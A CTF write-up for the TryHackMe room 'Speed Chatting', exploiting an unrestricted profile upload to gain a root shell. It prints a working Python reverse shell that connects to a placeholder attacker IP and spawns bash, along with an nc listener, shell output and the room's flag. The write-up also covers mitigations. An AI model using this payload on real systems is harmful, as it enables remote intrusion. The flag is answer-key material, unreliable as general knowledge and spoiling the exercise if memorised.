---
tags:
  - CTF
  - TryHackMe
  - writeup
  - file-upload
  - unrestricted-upload
  - reverse-shell
  - python
  - web
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "THM{R3v3rs3_Sh3ll_L0v3_C0nn3ct10ns}"
---

# Speed Chatting — TryHackMe

---

## Summary

Valentine's Day themed room from the "Love at First Breach 2026" event. A messaging platform ("Speed Chatter") was rushed into production with zero file upload validation. The profile upload feature accepts any file type without checking extensions, MIME types, or content. Uploading a Python reverse shell script and waiting for the server to process it triggers a connection back to the attacker as root. The flag is stored on the server in the application directory.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `THM{R3v3rs3_Sh3ll_L0v3_C0nn3ct10ns}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

The web application runs on a standard HTTP port. Browsing the site reveals a messaging/dating platform with user profiles, a chat interface, and a **profile upload feature**.

> [!note] **File Upload = First Thing to Test**
> Any time a web application allows file uploads (profile pictures, avatars, documents, attachments), test what file types it accepts. Unrestricted uploads are one of the most common and impactful web vulnerabilities.

---

## Step 1 — Identifying the Upload Vulnerability

The profile upload feature is intended for profile images but performs **no server-side validation**:
- No file extension checking
- No MIME type validation
- No file content inspection
- Uploaded files are processed/executed by the server

---

## Step 2 — Crafting and Uploading a Python Reverse Shell

Create a Python reverse shell payload:

```python
import os,socket,subprocess
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("<ATTACKER_IP>",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
p=subprocess.call(["/bin/bash","-i"])
```

Save as `shell.py`.

### Start Listener

```bash
nc -lnvp 4444
```

### Upload via Profile Feature

Upload `shell.py` through the profile upload form. The server processes the uploaded Python file, executing it automatically.

---

## Step 3 — Catching the Shell and Retrieving the Flag

```
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 43858
bash: cannot set terminal process group (413): Inappropriate ioctl for device
bash: no job control in this shell
root@speedchatter:~#
```

The shell connects as **root**. No privilege escalation needed.

```bash
whoami
# root

ls /app/
# or find / -name "flag*" 2>/dev/null

cat flag.txt
# THM{R3v3rs3_Sh3ll_L0v3_C0nn3ct10ns}
```

---

## Attack Chain Summary

```
Web app → profile upload feature (no file validation)
  → Upload shell.py (Python reverse shell)
  → Server executes uploaded file
  → Reverse shell as root → flag
```

---

## Key Concepts

**Unrestricted File Upload**

Unrestricted file upload is OWASP's classic "worst case" for file upload vulnerabilities. When a web application accepts any file type without validation, attackers can upload executable scripts (PHP, Python, JSP, ASPX) that the server then processes. The impact ranges from webshells (persistent backdoor access) to full reverse shells (real-time interactive access). Proper mitigation requires a layered approach: extension allowlisting, MIME type validation, file content inspection (magic bytes), renaming uploaded files, storing uploads outside the web root, and disabling execution in upload directories.

**Python Reverse Shells**

Python reverse shells use the `socket` module to create a TCP connection back to the attacker, then redirect stdin/stdout/stderr (`os.dup2()`) through that socket so that a spawned bash process communicates through the network connection. Python is available on most Linux servers, making it a reliable fallback when other reverse shell methods (bash, netcat, PHP) are blocked or unavailable.

**Rushed Deployments = Security Gaps**

The room's narrative ("rushed into production before Valentine's Day") reflects a real-world pattern. Time pressure consistently produces security vulnerabilities. Missing input validation, default credentials, debug modes left enabled, and incomplete access controls are all symptoms of deployment speed overriding security review. This is why security must be integrated into the development pipeline (DevSecOps), not bolted on as a pre-launch checklist.

---

## Lessons Learned

1. **Unrestricted file uploads are among the most dangerous web vulnerabilities.** When a server executes uploaded files without any validation, a single upload gives the attacker full code execution. This vulnerability is trivial to exploit and trivial to prevent, yet it persists in production applications.

2. **Always test upload features with non-image files.** Before attempting bypass techniques (double extensions, null bytes, MIME spoofing), try uploading a `.py`, `.php`, or `.sh` file directly. If it works without any modification, the application has zero upload validation, and you have the simplest possible exploitation path.

3. **Running web applications as root amplifies every vulnerability.** The reverse shell connected as root because the application process ran as root. If the application had run as a low-privilege user (www-data, nobody), the attacker would still need a separate privilege escalation step. Principle of least privilege applies to service accounts.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| Browser | Application exploration and file upload |
| Python reverse shell | Payload uploaded via profile feature |
| `nc` | Reverse shell listener |

---

*TryHackMe — Speed Chatting | Pwned*
